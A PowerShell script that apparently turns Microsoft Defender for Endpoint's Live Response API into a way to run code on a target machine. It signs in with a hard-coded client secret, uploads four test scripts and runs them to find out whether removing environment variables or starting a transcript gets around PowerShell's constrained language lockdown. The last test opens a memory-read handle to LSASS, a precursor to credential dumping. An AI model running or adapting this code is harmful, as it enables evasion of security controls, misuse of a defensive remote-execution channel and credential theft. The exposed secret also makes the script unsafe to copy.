# ====================================================================
#     EMPIRICAL VERIFICATION: Transcript vs Direct Execution
#     Tests Add-Type in 4 scenarios to identify what actually matters
#     Runs on BH via Official MDE API
#     Compatible with Windows PowerShell 5.1
# ====================================================================

param(
    [Parameter(Mandatory=$false)]
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",

    [Parameter(Mandatory=$false)]
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",

    [Parameter(Mandatory=$false)]
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",

    [Parameter(Mandatory=$false)]
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$VerbosePreference = "Continue"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  EMPIRICAL VERIFICATION: 4 Execution Context Tests" -ForegroundColor Cyan
Write-Host "  Tests: Add-Type with/without Transcript and Env Sanitization" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ================== AUTHENTICATION ==================
Write-Host "`n[AUTH] Authenticating..." -ForegroundColor Yellow
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = 'grant_type=client_credentials' + '&client_id=' + $AppId + '&client_secret=' + $escapedSecret + '&resource=https://api.securitycenter.microsoft.com'
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "Token obtained" -ForegroundColor Green
$authHeader = @{ "Authorization" = "Bearer $token" }
$jsonHeaders = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ================== UPLOAD HELPER ==================
function Upload-ToLibrary {
    param([string]$Token, [string]$Content, [string]$FileName)
    $tempFile = [System.IO.Path]::GetTempFileName()
    Set-Content -Path $tempFile -Value $Content -Encoding UTF8
    $uploaded = $false
    try {
        $boundary = [System.Guid]::NewGuid().ToString()
        $LF = "`r`n"
        $fileBytes = [System.IO.File]::ReadAllBytes($tempFile)
        $fileEnc = [System.Text.Encoding]::GetEncoding('ISO-8859-1').GetString($fileBytes)
        $bodyLines = @(
            "--$boundary",
            'Content-Disposition: form-data; name="HasParameters"',
            "",
            "false",
            "--$boundary",
            'Content-Disposition: form-data; name="Description"',
            "",
            "verification test",
            "--$boundary",
            'Content-Disposition: form-data; name="OverrideIfExists"',
            "",
            "true",
            "--$boundary",
            "Content-Disposition: form-data; name=`"file`"; filename=`"$FileName`"",
            "Content-Type: application/octet-stream",
            "",
            $fileEnc,
            "--$boundary--"
        )
        $body = $bodyLines -join $LF
        $uploadHeaders = @{ "Authorization" = "Bearer $Token" }
        $response = Invoke-WebRequest -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Method Post -Headers $uploadHeaders -ContentType "multipart/form-data; boundary=$boundary" -Body $body -UseBasicParsing -ErrorAction Stop
        if ($response -and $response.Content -match '"sha256"') { $uploaded = $true }
    } catch {
        Write-Host "    PS upload failed, trying curl..." -ForegroundColor Gray
    }
    if (-not $uploaded) {
        $curlExe = $null
        if (Get-Command curl.exe -ErrorAction SilentlyContinue) { $curlExe = 'curl.exe' }
        if ($curlExe) {
            $curlArgs = @('-sS', '-w', "`n%{http_code}", '-X', 'POST', '-H', "Authorization: Bearer $Token", '-F', 'HasParameters=false', '-F', 'Description=verification', '-F', 'OverrideIfExists=true', '-F', "file=@$tempFile;filename=$FileName", 'https://api.securitycenter.microsoft.com/api/libraryfiles')
            $curlResult = & $curlExe @curlArgs 2>&1
            $curlOutput = $curlResult -join "`n"
            $curlLines = $curlOutput -split "`n"
            $httpStatus = $curlLines[-1]
            if ($httpStatus -match "^2\d\d$") { $uploaded = $true }
        }
    }
    Remove-Item $tempFile -Force -ErrorAction SilentlyContinue
    return $uploaded
}

function Run-AndGetResult {
    param([string]$Token, [string]$TargetMachineId, [string]$FileName, [hashtable]$Headers)

    $cmdObj = @{
        Commands = @(
            @{
                type = "RunScript"
                params = @( @{ key = "ScriptName"; value = $FileName } )
            }
        )
        Comment = "Verification test"
    }
    $executeCommand = $cmdObj | ConvertTo-Json -Depth 5

    $actionId = $null
    try {
        $response = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$TargetMachineId/runliveresponse" -Headers $Headers -Method POST -Body $executeCommand
        $actionId = $response.id
        Write-Host "    Action ID: $actionId" -ForegroundColor Gray
    } catch {
        Write-Host "    Execution failed: $_" -ForegroundColor Red
        return "EXECUTION_FAILED: $_"
    }

    # Wait for completion (up to 2 minutes)
    $succeeded = $false
    for ($i = 1; $i -le 40; $i++) {
        Start-Sleep -Seconds 3
        try {
            $statusHeaders = @{ "Authorization" = "Bearer $Token" }
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $statusHeaders -Method GET
            if ($status.status -eq "Succeeded") {
                Write-Host "    Succeeded" -ForegroundColor Green
                $succeeded = $true
                break
            }
            elseif ($status.status -eq "Failed") {
                Write-Host "    Failed" -ForegroundColor Red
                return "ACTION_FAILED"
            }
        } catch {}
        $elapsed = $i * 3
        if (($i % 10) -eq 0) { Write-Host "    Waiting... ${elapsed}s" -ForegroundColor Gray }
    }

    if (-not $succeeded) {
        Write-Host "    Timed out waiting for result" -ForegroundColor Red
        return "TIMEOUT"
    }

    # Get result
    try {
        $dlHeaders = @{ "Authorization" = "Bearer $Token" }
        $dlUrl = "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)"
        $dlResponse = Invoke-RestMethod -Uri $dlUrl -Headers $dlHeaders -Method GET
        if ($dlResponse.value) {
            $content = Invoke-WebRequest -Uri $dlResponse.value -UseBasicParsing
            $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
            try {
                $json = $text | ConvertFrom-Json
                return $json.script_output
            } catch {
                return $text
            }
        }
    } catch {
        return "RESULT_RETRIEVAL_FAILED: $_"
    }
    return "NO_RESULT"
}

# ====================================================================
# TEST 1: BARE - No transcript, no env sanitization
# This is what _loader.ps1 does
# ====================================================================
$test1_script = @'
$ErrorActionPreference = 'Continue'
Write-Output "=========================================="
Write-Output "TEST 1: BARE (no transcript, no env sanitize)"
Write-Output "=========================================="
Write-Output "Time: $(Get-Date)"
Write-Output "User: $(whoami)"
Write-Output "PID: $PID"
Write-Output "Parent: $((Get-WmiObject Win32_Process -Filter "ProcessId = $PID").ParentProcessId)"
Write-Output ""

# Check Language Mode
Write-Output "[LANGUAGE MODE]"
Write-Output "  Mode: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output ""

# Check __PSLockdownPolicy
Write-Output "[ENV: __PSLockdownPolicy]"
$lockdown = [Environment]::GetEnvironmentVariable('__PSLockdownPolicy')
if ($lockdown) { Write-Output "  VALUE: $lockdown" } else { Write-Output "  NOT SET" }
Write-Output ""

# List ALL environment variables (to see what LR injects)
Write-Output "[ALL ENVIRONMENT VARIABLES]"
Get-ChildItem env: | Sort-Object Name | ForEach-Object { Write-Output "  $($_.Name) = $($_.Value)" }
Write-Output ""

# Try Add-Type DIRECTLY
Write-Output "[ADD-TYPE TEST - BARE]"
try {
    Add-Type @"
using System;
public class TestBare {
    public static string Hello() { return "Add-Type WORKS (bare, no transcript, no env clean)"; }
}
"@
    $result = [TestBare]::Hello()
    Write-Output "  RESULT: $result"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

# Try P/Invoke
Write-Output "[P/INVOKE TEST - BARE]"
try {
    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class NativeBare {
    [DllImport("kernel32.dll")]
    public static extern uint GetCurrentProcessId();
}
"@
    $pid2 = [NativeBare]::GetCurrentProcessId()
    Write-Output "  GetCurrentProcessId: $pid2"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""
Write-Output "TEST 1 COMPLETE"
'@

# ====================================================================
# TEST 2: ENV SANITIZE ONLY - No transcript, but clean env vars
# This isolates whether env sanitization alone enables Add-Type
# ====================================================================
$test2_script = @'
$ErrorActionPreference = 'Continue'
Write-Output "=========================================="
Write-Output "TEST 2: ENV SANITIZE ONLY (no transcript)"
Write-Output "=========================================="
Write-Output "Time: $(Get-Date)"
Write-Output "User: $(whoami)"
Write-Output ""

# Check Language Mode BEFORE
Write-Output "[BEFORE ENV SANITIZE]"
Write-Output "  Language Mode: $($ExecutionContext.SessionState.LanguageMode)"
$lockdown = [Environment]::GetEnvironmentVariable('__PSLockdownPolicy')
if ($lockdown) { Write-Output "  __PSLockdownPolicy: $lockdown" } else { Write-Output "  __PSLockdownPolicy: NOT SET" }
Write-Output ""

# Sanitize environment (same as TranscriptEngine.ps1)
$preserveVars = @('SystemRoot','SystemDrive','TEMP','TMP','ComSpec','Path','PROCESSOR_ARCHITECTURE','PSModulePath','PATHEXT')
$removedVars = @()
Get-ChildItem env: | Where-Object { $preserveVars -notcontains $_.Name } | ForEach-Object {
    $removedVars += $_.Name
    Remove-Item "env:\$($_.Name)" -Force -ErrorAction SilentlyContinue
}
Write-Output "[REMOVED ENV VARS]"
Write-Output "  Count: $($removedVars.Count)"
Write-Output "  Vars: $($removedVars -join ', ')"
Write-Output ""

# Check Language Mode AFTER
Write-Output "[AFTER ENV SANITIZE]"
Write-Output "  Language Mode: $($ExecutionContext.SessionState.LanguageMode)"
$lockdown2 = [Environment]::GetEnvironmentVariable('__PSLockdownPolicy')
if ($lockdown2) { Write-Output "  __PSLockdownPolicy: $lockdown2" } else { Write-Output "  __PSLockdownPolicy: NOT SET" }
Write-Output ""

# Try Add-Type
Write-Output "[ADD-TYPE TEST - ENV SANITIZED]"
try {
    Add-Type @"
using System;
public class TestEnvClean {
    public static string Hello() { return "Add-Type WORKS (env sanitized, no transcript)"; }
}
"@
    $result = [TestEnvClean]::Hello()
    Write-Output "  RESULT: $result"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

# Try P/Invoke
Write-Output "[P/INVOKE TEST - ENV SANITIZED]"
try {
    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class NativeEnvClean {
    [DllImport("kernel32.dll")]
    public static extern uint GetCurrentProcessId();
}
"@
    $pid2 = [NativeEnvClean]::GetCurrentProcessId()
    Write-Output "  GetCurrentProcessId: $pid2"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""
Write-Output "TEST 2 COMPLETE"
'@

# ====================================================================
# TEST 3: TRANSCRIPT ONLY - Transcript wrapper but NO env sanitization
# This isolates whether transcript itself changes anything
# ====================================================================
$test3_script = @'
$ErrorActionPreference = 'Continue'

$transcriptPath = "$env:TEMP\verify_test3_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"
Start-Transcript -Path $transcriptPath -Force 2>&1 | Out-Null

Write-Output "=========================================="
Write-Output "TEST 3: TRANSCRIPT ONLY (no env sanitize)"
Write-Output "=========================================="
Write-Output "Time: $(Get-Date)"
Write-Output "User: $(whoami)"
Write-Output ""

# Check Language Mode
Write-Output "[INSIDE TRANSCRIPT]"
Write-Output "  Language Mode: $($ExecutionContext.SessionState.LanguageMode)"
$lockdown = [Environment]::GetEnvironmentVariable('__PSLockdownPolicy')
if ($lockdown) { Write-Output "  __PSLockdownPolicy: $lockdown" } else { Write-Output "  __PSLockdownPolicy: NOT SET" }
Write-Output ""

# List env vars
Write-Output "[ALL ENVIRONMENT VARIABLES (inside transcript)]"
Get-ChildItem env: | Sort-Object Name | ForEach-Object { Write-Output "  $($_.Name) = $($_.Value)" }
Write-Output ""

# Try Add-Type
Write-Output "[ADD-TYPE TEST - TRANSCRIPT ONLY]"
try {
    Add-Type @"
using System;
public class TestTranscript {
    public static string Hello() { return "Add-Type WORKS (transcript only, no env clean)"; }
}
"@
    $result = [TestTranscript]::Hello()
    Write-Output "  RESULT: $result"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

# Try P/Invoke
Write-Output "[P/INVOKE TEST - TRANSCRIPT ONLY]"
try {
    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class NativeTranscript {
    [DllImport("kernel32.dll")]
    public static extern uint GetCurrentProcessId();
}
"@
    $pid2 = [NativeTranscript]::GetCurrentProcessId()
    Write-Output "  GetCurrentProcessId: $pid2"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

Stop-Transcript 2>&1 | Out-Null
Write-Output "TRANSCRIPT CONTENT:"
Get-Content $transcriptPath | Write-Output
Remove-Item $transcriptPath -Force -ErrorAction SilentlyContinue
Write-Output "TEST 3 COMPLETE"
'@

# ====================================================================
# TEST 4: FULL - Transcript + env sanitization (proven-methods approach)
# This is what the original proven-methods scripts do
# ====================================================================
$test4_script = @'
$ErrorActionPreference = 'Continue'

# Sanitize FIRST (before transcript)
$preserveVars = @('SystemRoot','SystemDrive','TEMP','TMP','ComSpec','Path','PROCESSOR_ARCHITECTURE','PSModulePath','PATHEXT')
$removedCount = 0
Get-ChildItem env: | Where-Object { $preserveVars -notcontains $_.Name } | ForEach-Object {
    $removedCount++
    Remove-Item "env:\$($_.Name)" -Force -ErrorAction SilentlyContinue
}

$transcriptPath = "$env:TEMP\verify_test4_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"
Start-Transcript -Path $transcriptPath -Force 2>&1 | Out-Null

Write-Output "=========================================="
Write-Output "TEST 4: FULL (transcript + env sanitize)"
Write-Output "=========================================="
Write-Output "Time: $(Get-Date)"
Write-Output "User: $(whoami)"
Write-Output "Env vars removed: $removedCount"
Write-Output ""

# Check Language Mode
Write-Output "[CONTEXT]"
Write-Output "  Language Mode: $($ExecutionContext.SessionState.LanguageMode)"
$lockdown = [Environment]::GetEnvironmentVariable('__PSLockdownPolicy')
if ($lockdown) { Write-Output "  __PSLockdownPolicy: $lockdown" } else { Write-Output "  __PSLockdownPolicy: NOT SET" }
Write-Output ""

# Try Add-Type
Write-Output "[ADD-TYPE TEST - FULL]"
try {
    Add-Type @"
using System;
public class TestFull {
    public static string Hello() { return "Add-Type WORKS (full: transcript + env clean)"; }
}
"@
    $result = [TestFull]::Hello()
    Write-Output "  RESULT: $result"
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

# Try P/Invoke + LSASS handle (the real test)
Write-Output "[P/INVOKE + LSASS TEST - FULL]"
try {
    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class NativeFull {
    [DllImport("kernel32.dll")]
    public static extern IntPtr OpenProcess(int access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    public static extern uint GetCurrentProcessId();
}
"@
    $myPid = [NativeFull]::GetCurrentProcessId()
    Write-Output "  GetCurrentProcessId: $myPid"

    $lsass = Get-Process lsass -ErrorAction SilentlyContinue
    if ($lsass) {
        $handle = [NativeFull]::OpenProcess(0x10, $false, $lsass.Id)
        $handleInt = [Int64]$handle
        Write-Output "  LSASS PID: $($lsass.Id)"
        Write-Output "  LSASS Handle (PROCESS_VM_READ): $handleInt"
        if ($handle -ne [IntPtr]::Zero) { [NativeFull]::CloseHandle($handle) | Out-Null }
    }
    Write-Output "  STATUS: SUCCESS"
} catch {
    Write-Output "  ERROR: $_"
    Write-Output "  STATUS: FAILED"
}
Write-Output ""

Stop-Transcript 2>&1 | Out-Null
Write-Output "TRANSCRIPT CONTENT:"
Get-Content $transcriptPath | Write-Output
Remove-Item $transcriptPath -Force -ErrorAction SilentlyContinue
Write-Output "TEST 4 COMPLETE"
'@

# ====================================================================
# EXECUTE ALL 4 TESTS
# ====================================================================
$tests = @(
    @{ Name = "TEST 1: BARE"; Script = $test1_script; File = "verify_test1_bare.ps1" },
    @{ Name = "TEST 2: ENV SANITIZE ONLY"; Script = $test2_script; File = "verify_test2_envsanitize.ps1" },
    @{ Name = "TEST 3: TRANSCRIPT ONLY"; Script = $test3_script; File = "verify_test3_transcript.ps1" },
    @{ Name = "TEST 4: FULL"; Script = $test4_script; File = "verify_test4_full.ps1" }
)

$results = @{}

foreach ($test in $tests) {
    Write-Host "" -ForegroundColor Yellow
    Write-Host "========================================================" -ForegroundColor Yellow
    Write-Host "  $($test.Name)" -ForegroundColor Yellow
    Write-Host "========================================================" -ForegroundColor Yellow

    Write-Host "  Uploading $($test.File)..." -ForegroundColor Gray
    $uploaded = Upload-ToLibrary -Token $token -Content $test.Script -FileName $test.File
    if (-not $uploaded) {
        Write-Host "  Upload failed!" -ForegroundColor Red
        $results[$test.Name] = "UPLOAD_FAILED"
        continue
    }
    Write-Host "  Uploaded" -ForegroundColor Green

    Write-Host "  Executing on target..." -ForegroundColor Gray
    $result = Run-AndGetResult -Token $token -TargetMachineId $MachineId -FileName $test.File -Headers $jsonHeaders
    $results[$test.Name] = $result

    Write-Host "" -ForegroundColor Cyan
    Write-Host "  -- OUTPUT --" -ForegroundColor Cyan
    Write-Host $result -ForegroundColor White
    Write-Host "  -- END --" -ForegroundColor Cyan

    # Cleanup library file
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$($test.File)" -Headers $authHeader -Method DELETE -ErrorAction SilentlyContinue | Out-Null
    } catch {}

    # Delay between tests to avoid session conflicts
    Write-Host "  Waiting 10s before next test..." -ForegroundColor Gray
    Start-Sleep -Seconds 10
}

# ====================================================================
# SUMMARY
# ====================================================================
Write-Host "" -ForegroundColor Green
Write-Host ""
Write-Host "================================================================" -ForegroundColor Green
Write-Host "                    VERIFICATION SUMMARY" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

foreach ($test in $tests) {
    $output = $results[$test.Name]
    $addTypeOk = $output -match "Add-Type WORKS"
    $pinvokeOk = $output -match "GetCurrentProcessId: \d+"

    $langMode = "UNKNOWN"
    if ($output -match "Language Mode:\s+(\w+)") { $langMode = $Matches[1] }
    $lockdownVal = "UNKNOWN"
    if ($output -match "__PSLockdownPolicy:\s+(\S+)") { $lockdownVal = $Matches[1] }

    if ($addTypeOk -and $pinvokeOk) {
        $statusText = "ALL PASSED"
        $color = "Green"
    } elseif ($addTypeOk) {
        $statusText = "Add-Type OK, P/Invoke FAILED"
        $color = "Yellow"
    } else {
        $statusText = "FAILED"
        $color = "Red"
    }

    Write-Host ""
    Write-Host "  $($test.Name)" -ForegroundColor White
    Write-Host "    Status: $statusText" -ForegroundColor $color
    Write-Host "    Language Mode: $langMode" -ForegroundColor Gray
    Write-Host "    __PSLockdownPolicy: $lockdownVal" -ForegroundColor Gray
}

Write-Host ""
Write-Host "========================================================" -ForegroundColor Cyan
Write-Host "  INTERPRETATION:" -ForegroundColor Cyan
Write-Host "  If TEST 1 passes: Add-Type works natively (no bypass needed)" -ForegroundColor White
Write-Host "  If TEST 1 fails but 2 passes: Env sanitization is the key" -ForegroundColor White
Write-Host "  If TEST 1 fails but 3 passes: Transcript itself is the bypass" -ForegroundColor White
Write-Host "  If only TEST 4 passes: Both transcript + env needed together" -ForegroundColor White
Write-Host "========================================================" -ForegroundColor Cyan
